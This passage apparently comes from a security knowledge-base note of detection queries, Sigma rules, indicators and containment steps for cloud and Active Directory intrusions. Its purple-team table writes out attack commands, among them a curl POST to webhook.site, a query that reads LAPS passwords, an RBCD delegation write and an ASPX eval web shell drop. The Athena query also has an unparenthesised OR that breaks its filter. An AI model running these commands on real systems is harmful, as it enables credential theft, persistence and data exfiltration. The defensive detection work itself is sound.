> [!blue-team] KQL_DETECTION // ENTRA ID APPLICATION CREDENTIAL & ROLE BACKDOOR
> ```kusto
> AuditLogs
> | where TimeGenerated > ago(7d)
> | where OperationName in ("Add service principal credentials", "Add app role assignment to service principal", "Add member to role")
> | extend InitiatorAppId = tostring(InitiatedBy.app.appId)
> | extend InitiatorAppName = tostring(InitiatedBy.app.displayName)
> | extend TargetResource = tostring(TargetResources[0].displayName)
> | extend TargetId = tostring(TargetResources[0].id)
> | extend ModifiedProperties = TargetResources[0].modifiedProperties
> | mv-expand ModifiedProperties
> | extend PropertyName = tostring(ModifiedProperties.displayName)
> | extend NewValue = tostring(ModifiedProperties.newValue)
> | where PropertyName in ("KeyDescription", "Role.DisplayName", "AppAddress")
> | project TimeGenerated, OperationName, InitiatorAppName, InitiatorAppId, TargetResource, PropertyName, NewValue, AADTenantId
> | order by TimeGenerated desc
> ```

### 2. AWS CloudTrail High-Frequency Permission Probe Hunting
Detect autonomous agentic reconnaissance bursts probing IAM authorization boundaries:

> [!blue-team] CLOUDTRAIL_ATHENA // IAM PERMISSION BURST ANOMALY DETECTION
> ```sql
> SELECT
>     useridentity.arn AS actor_arn,
>     eventsource,
>     eventname,
>     COUNT(*) AS event_count,
>     MIN(eventtime) AS start_window,
>     MAX(eventtime) AS end_window,
>     date_diff('second', from_iso8601_timestamp(MIN(eventtime)), from_iso8601_timestamp(MAX(eventtime))) AS burst_duration_sec
> FROM cloudtrail_logs
> WHERE eventsource = 'iam.amazonaws.com'
>   AND eventname LIKE 'Get%' OR eventname LIKE 'List%'
>   AND eventtime > to_iso8601(current_timestamp - interval '24' hour)
> GROUP BY useridentity.arn, eventsource, eventname
> HAVING COUNT(*) >= 20 AND date_diff('second', from_iso8601_timestamp(MIN(eventtime)), from_iso8601_timestamp(MAX(eventtime))) <= 30
> ORDER BY event_count DESC;
> ```

---

## 🛡️ Production Sigma Rules for Threat Hunting

### Sigma Rule 01: Entra ID Service Principal Additional Rogue Credentials Added

> [!blue-team] SIGMA_DETECTION // RULE 01: ENTRA ID ROGUE APPLICATION CREDENTIAL ADDED
> ```yaml
> title: Service Principal Rogue Additional Credential Added
> id: 8d2c94a1-71e4-4a29-873b-48f11c75c899
> status: production
> description: Detects instances where an existing Service Principal or Application Registration in Microsoft Entra ID has an additional password or key credential added.
> references:
>     - https://attack.mitre.org/techniques/T1098.001/
>     - https://threatmon.io/inside-artex-ai-powered-intrusions/
> tags:
>     - attack.persistence
>     - attack.privilege_escalation
>     - attack.t1098.001
> logsource:
>     service: auditlogs
>     product: azure
> detection:
>     selection:
>         OperationName:
>             - 'Add service principal credentials'
>             - 'Update application – Certificates and secrets management'
>         Result: 'success'
>     filter_known_automation:
>         InitiatedBy.app.displayName:
>             - 'Terraform Cloud Core'
>             - 'GitHub Enterprise Actions'
>     condition: selection and not filter_known_automation
> falsepositives:
>     - Legitimate CI/CD service principal secret rotation workflows
> level: high
> ```

---

### Sigma Rule 02: AWS CloudTrail High-Frequency IAM Permission Enumeration Burst

> [!blue-team] SIGMA_DETECTION // RULE 02: HIGH-FREQUENCY IAM PERMISSION PROBE
> ```yaml
> title: High-Velocity IAM Permission Enumeration Burst
> id: 4b182a93-ef12-4822-9a72-7824df9021b4
> status: production
> description: Detects a rapid burst of IAM permission checks (20+ events in under 30 seconds) indicating automated agentic exploration (ARTEX behavior).
> references:
>     - https://attack.mitre.org/techniques/T1087.004/
> tags:
>     - attack.discovery
>     - attack.t1087.004
> logsource:
>     service: cloudtrail
>     product: aws
> detection:
>     selection:
>         eventSource: 'iam.amazonaws.com'
>         eventName:
>             - 'GetPolicy'
>             - 'GetRole'
>             - 'GetUser'
>             - 'ListAttachedUserPolicies'
>             - 'ListAttachedRolePolicies'
>             - 'SimulatePrincipalPolicy'
>     timeframe: 30s
>     condition: selection | count() by userIdentity.arn > 20
> falsepositives:
>     - Security auditing tools (e.g. ScoutSuite, Prowler) executed by authorized administrators
> level: high
> ```

---

### Sigma Rule 03: Suspicious DLL Sideloading via Masqueraded Executable

> [!blue-team] SIGMA_DETECTION // RULE 03: SVCHOST.EXE MASQUERADING & SIDELOADING
> ```yaml
> title: Masqueraded Svchost Executing Outside System32
> id: 1f92e429-1a05-4f48-a89e-36f5d8172905
> status: production
> description: Detects svchost.exe executing from user-writable directories (e.g. C:\ProgramData\, C:\Users\Public\) side-loading graphics/gamehook DLLs.
> references:
>     - https://attack.mitre.org/techniques/T1036.005/
>     - https://attack.mitre.org/techniques/T1574.002/
> tags:
>     - attack.defense_evasion
>     - attack.t1036.005
>     - attack.t1574.002
> logsource:
>     category: process_creation
>     product: windows
> detection:
>     selection:
>         Image|endswith: '\svchost.exe'
>     filter_system_paths:
>         Image|startswith:
>             - 'C:\Windows\System32\'
>             - 'C:\Windows\SysWOW64\'
>     condition: selection and not filter_system_paths
> falsepositives:
>     - None observed in production enterprise environments
> level: critical
> ```

---

### Sigma Rule 04: Anomalous Data Exfiltration via Webhook.site Infrastructure

> [!blue-team] SIGMA_DETECTION // RULE 04: ANOMALOUS WEBHOOK.SITE EXFILTRATION
> ```yaml
> title: Outbound HTTP POST to Webhook.site Staging Endpoint
> id: a9182bf1-7e3c-4911-9a72-8824df9021a9
> status: production
> description: Detects processes transmitting outbound HTTP POST requests to webhook.site URLs, indicative of ARTEX rotating exfiltration.
> references:
>     - https://attack.mitre.org/techniques/T1048.003/
> tags:
>     - attack.exfiltration
>     - attack.t1048.003
> logsource:
>     category: network_connection
>     product: windows
> detection:
>     selection:
>         DestinationHostname|endswith: '.webhook.site'
>         DestinationPort:
>             - 80
>             - 443
>     condition: selection
> falsepositives:
>     - Webhook developers testing temporary APIs (filter by developer workstations)
> level: high
> ```

---

### Sigma Rule 05: Active Directory RBCD Delegation Attribute Modification

> [!blue-team] SIGMA_DETECTION // RULE 05: RBCD ATTRIBUTE MODIFICATION
> ```yaml
> title: Computer Object AllowedToActOnBehalf Attribute Modification
> id: c382a1b9-7e4a-4c22-b432-45d886915b02
> status: production
> description: Detects modifications to the msDS-AllowedToActOnBehalfOfOtherIdentity attribute on Active Directory computer objects.
> references:
>     - https://attack.mitre.org/techniques/T1098/
> tags:
>     - attack.persistence
>     - attack.privilege_escalation
>     - attack.t1098
> logsource:
>     product: windows
>     service: security
> detection:
>     selection:
>         EventID: 4742 # A computer account was changed
>         AttributeLDAPDisplayName: 'msDS-AllowedToActOnBehalfOfOtherIdentity'
>     condition: selection
> falsepositives:
>     - Legitimate Exchange or Kerberos delegation reconfigurations
> level: high
> ```

---

## 💜 Purple Team Adversary Emulation & Verification Runbook

Validate your security operations center (SOC) detection posture using controlled Atomic Red Team emulation:

<!-- HOLOGRAPHIC PURPLE TEAM EMULATION MATRIX -->
<div class="holo-glass-container holo-purple-accent holo-grid-bg" style="margin: 20px 0;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(176, 38, 255, 0.4); padding-bottom: 8px; margin-bottom: 14px;">
    <span style="color: #b026ff; font-weight: bold; font-size: 13px; letter-spacing: 0.8px;">💜 PURPLE TEAM ATOMIC VERIFICATION MATRIX // ARTEX TTPs</span>
    <span class="holo-badge holo-badge-purple">8-POINT COMPLIANCE AUDIT</span>
  </div>
  
  <div style="overflow-x: auto;">
    <table style="width: 100%; border-collapse: collapse; font-size: 11px; font-family: var(--font-monospace, monospace);">
      <thead>
        <tr style="border-bottom: 2px solid rgba(176, 38, 255, 0.4); color: #e0f7f6; background: rgba(176, 38, 255, 0.08);">
          <th style="padding: 10px; text-align: left;">TEST ID</th>
          <th style="padding: 10px; text-align: left;">MITRE TECHNIQUE</th>
          <th style="padding: 10px; text-align: left;">ATOMIC EMULATION COMMAND</th>
          <th style="padding: 10px; text-align: left;">EXPECTED DETECTION</th>
          <th style="padding: 10px; text-align: center;">AUDIT LOG</th>
        </tr>
      </thead>
      <tbody>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-T1098-01</td>
          <td style="padding: 10px; color: #00f0ff;">Rogue App Password Injection</td>
          <td style="padding: 10px;"><code>az ad app credential reset --id {app-id} --append</code></td>
          <td style="padding: 10px; color: #00ff66;">Sigma <code>azure_sp_rogue_credential</code></td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-cyan">Entra AuditLogs</span></td>
        </tr>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06); background: rgba(255, 255, 255, 0.02);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-T1087-01</td>
          <td style="padding: 10px; color: #00f0ff;">High-Frequency IAM Burst</td>
          <td style="padding: 10px;"><code>for i in {1..25}; do aws iam get-user; done</code></td>
          <td style="padding: 10px; color: #00ff66;">Sigma <code>aws_iam_permission_burst</code></td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-purple">AWS CloudTrail</span></td>
        </tr>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-T1574-01</td>
          <td style="padding: 10px; color: #00f0ff;">Masqueraded Sideloading</td>
          <td style="padding: 10px;"><code>cmd /c copy certutil.exe C:\Temp\svchost.exe &amp;&amp; C:\Temp\svchost.exe</code></td>
          <td style="padding: 10px; color: #00ff66;">Sigma <code>svchost_abnormal_path</code></td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-cyan">Sysmon EID 1</span></td>
        </tr>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06); background: rgba(255, 255, 255, 0.02);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-T1048-01</td>
          <td style="padding: 10px; color: #00f0ff;">Webhook.site Data Egress</td>
          <td style="padding: 10px;"><code>curl -X POST https://webhook.site/test-uuid -d "telemetry=audit"</code></td>
          <td style="padding: 10px; color: #00ff66;">Sigma <code>webhook_site_exfil</code></td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-amber">Sysmon EID 3</span></td>
        </tr>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-T1003-01</td>
          <td style="padding: 10px; color: #00f0ff;">AD LAPS Attribute Query</td>
          <td style="padding: 10px;"><code>powershell -c "Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd"</code></td>
          <td style="padding: 10px; color: #00ff66;">LAPS Reconnaissance Directory Alert</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-purple">PowerShell 4104</span></td>
        </tr>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06); background: rgba(255, 255, 255, 0.02);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-T1098-02</td>
          <td style="padding: 10px; color: #00f0ff;">AD RBCD Attribute Write</td>
          <td style="padding: 10px;"><code>Set-ADComputer target-pc -PrincipalsAllowedToDelegateAccount fake$</code></td>
          <td style="padding: 10px; color: #00ff66;">Sigma <code>rbcd_attribute_changed</code></td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-cyan">Security EID 4742</span></td>
        </tr>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-T1110-01</td>
          <td style="padding: 10px; color: #00f0ff;">Burst Password Spraying</td>
          <td style="padding: 10px;"><code>pwsh -c "Invoke-RestMethod -Uri https://login.microsoftonline.com/..."</code></td>
          <td style="padding: 10px; color: #00ff66;">Entra ID Identity Protection Anomaly</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-red">Entra SignInLogs</span></td>
        </tr>
        <tr>
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-T1505-01</td>
          <td style="padding: 10px; color: #00f0ff;">Web Shell File Drop</td>
          <td style="padding: 10px;"><code>echo "&lt;% eval(Request('cmd')) %&gt;" &gt; C:\inetpub\wwwroot\shell.aspx</code></td>
          <td style="padding: 10px; color: #00ff66;">EDR Web Shell Write Alert</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-cyan">Sysmon EID 11</span></td>
        </tr>
      </tbody>
    </table>
  </div>
</div>

---

## 🔒 Enterprise Threat Hunting Leads & Indicators of Compromise (IOCs)

### 1. Network C2 Infrastructure & Defanged IP Artifacts

| IOC Value | Type | Threat Actor / Context | Telemetry Action |
| :--- | :--- | :--- | :--- |
| `144.172.64[.]99` | IPv4 | Storm-0940 // Password Spraying & Affected App | Network Edge Block & SIEM Correlate |
| `144.172.64[.]60` | IPv4 | Storm-0940 // Application Sign-in & Graph Recon | Entra ID Conditional Access Blacklist |
| `144.172.64[.]128`| IPv4 | Storm-0940 // M365 Sign-in Infrastructure | Tenant Ingress Block |
| `187.15.88[.]186` | IPv4 | Storm-0940 // Transient Graph Activity | Firewall Drop & Proxy Log Audit |
| `187.15.90[.]217` | IPv4 | Storm-0940 // Transient Graph Activity | Firewall Drop & Proxy Log Audit |
| `187.15.89[.]186` | IPv4 | Storm-0940 // Transient Graph Activity | Firewall Drop & Proxy Log Audit |
| `nginxmysql[.]com` | Domain | Vapor Panda // BLOODALCHEMY C2 Domain | DNS Sinkhole (`45.153.126.223`) |
| `sqlserver-sqlite[.]com` | Domain | Vapor Panda // BLOODALCHEMY C2 Domain | DNS Sinkhole (`89.46.234.50`) |
| `www[.]ddduuuppp[.]com` | Domain | Vapor Panda // BLOODALCHEMY C2 Domain | DNS Sinkhole (`192.121.47.20`) |

### 2. Host Forensics & File Integrity Signatures

| File Hash (SHA-256) | File Name / Type | Operational Attribution |
| :--- | :--- | :--- |
| `49fe70419fd19b81ca8d730a6ef7c1ec71b681d60b390761070d42686c7d2068` | `svchost.exe` (Renamed GameHook) | Vapor Panda BLOODALCHEMY Launcher |
| `3fb5a9fb3e2cb1d6208966bd4e55d10282d19c7250d827efa560463d60a12ee4` | `graphics-hook-filter64.dll` | Vapor Panda Search-Order Loader DLL |
| `364251838edfcf5ef1107fa692da3c5bd9a540482449f645992830134bf807ab` | `graphics-hook_config.bin` | Vapor Panda Encrypted Payload Blob |

### 3. File System & Process Hunting Signatures
* **Directory Artifacts:** `C:\ProgramData\artx5v\`
* **Process Arguments:** Process command lines containing `artx` or `artex` flags
* **Temporary Probe Files:** `artex-probe-*` in `%TEMP%` or `/tmp/`
* **Account Naming Anomalies:** User or Service Principal accounts matching `ArtexProbe*`

---

## 🛡️ Enterprise Containment & Supply Chain Hardening Runbook

<!-- HOLOGRAPHIC BLUE TEAM HARDENING GRID -->
<div class="holo-glass-container holo-blue-accent holo-grid-bg" style="margin: 20px 0;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 229, 255, 0.35); padding-bottom: 8px; margin-bottom: 14px;">
    <span style="color: #00e5ff; font-weight: bold; font-size: 13px; letter-spacing: 0.8px;">🛡️ DEFENSIVE ACTION RUNBOOK: CONTAINING CLOUD SUPPLY CHAIN COMPROMISE</span>
    <span class="holo-badge holo-badge-cyan">INCIDENT RESPONSE DIRECTIVE</span>
  </div>
  
  <div style="display: grid; grid-template-columns: repeat(auto-fit, minmax(240px, 1fr)); gap: 12px;">
    <div class="holo-subpanel" style="border-left: 3px solid #00f0ff;">
      <div style="color: #00f0ff; font-weight: bold; font-size: 11px;">1. REVOKE VENDOR INTEGRATION SECRETS</div>
      <div style="color: #a5c5dc; font-size: 10.5px; line-height: 1.5; margin-top: 4px;">
        Immediately revoke all client secrets and certificates for compromised third-party applications (e.g. ConnectWise Cloud Backup). <strong>Do not stop at disabling:</strong> inspect for newly created application registrations.
      </div>
    </div>
    
    <div class="holo-subpanel" style="border-left: 3px solid #ff0055;">
      <div style="color: #ff0055; font-weight: bold; font-size: 11px;">2. AUDIT SERVICE PRINCIPAL ROLES</div>
      <div style="color: #a5c5dc; font-size: 10.5px; line-height: 1.5; margin-top: 4px;">
        Review all directory role assignments in Microsoft Entra ID. Identify non-human identities holding <code>Global Administrator</code>, <code>Application.ReadWrite.All</code>, or <code>RoleManagement.ReadWrite.Directory</code>.
      </div>
    </div>
    
    <div class="holo-subpanel" style="border-left: 3px solid #00ff66;">
      <div style="color: #00ff66; font-weight: bold; font-size: 11px;">3. ENFORCE AWS IMDSv2 GLOBALLY</div>
      <div style="color: #a5c5dc; font-size: 10.5px; line-height: 1.5; margin-top: 4px;">
        Neutralize SSRF/XXE metadata scraping by mandating IMDSv2 (session token header required) across all EC2 instances via SCP:
        <code style="display: block; margin-top: 4px; color: #ffd700;">aws ec2 modify-instance-metadata-options --http-tokens required</code>
      </div>
    </div>
    
    <div class="holo-subpanel" style="border-left: 3px solid #b026ff;">
      <div style="color: #b026ff; font-weight: bold; font-size: 11px;">4. LOCKDOWN ACTIVE DIRECTORY RBCD</div>
      <div style="color: #a5c5dc; font-size: 10.5px; line-height: 1.5; margin-top: 4px;">
        Audit <code>msDS-AllowedToActOnBehalfOfOtherIdentity</code> across all Domain Controllers and critical servers. Set <code>MachineAccountQuota = 0</code> to block unprivileged domain computer creation.
      </div>
    </div>
  </div>
</div>

</div>

---

## 🔗 Knowledge Graph Neural Connections

* **Parent Operational Domain:** [[Cyber Command Deck|The Codex]]
* **Threat Intelligence Studio:** [[Tactical UI Library/Threat Intelligence & Adversary Dossiers|Threat Intelligence & Adversary Dossiers]]
* **Initial Access & Web Shells:** [[Offensive Security/Types Of Shells|Types Of Shells]] | [[Offensive Security/Initial FootHold|Initial FootHold]]
* **Privilege Escalation Primitives:** [[Offensive Security/Privilege Escalation|Privilege Escalation]]
* **Payload Staging & Egress:** [[Offensive Security/File Transfer|File Transfer]]
* **Incident Response & Forensic Triage:** [[00 - Incident Response]]
* **Central Attack Nexus:** [[Attack Surface Telemetry & Threat Defense Nexus]]
* **Design System Reference:** [[Tactical UI Library/Tactical UI Component Library|Tactical UI Component Library]]
* **Holographic Glassmorphic Engine:** [[Tactical UI Library/Holographic Cyber Operational Systems|Holographic Cyber Operational Systems]]
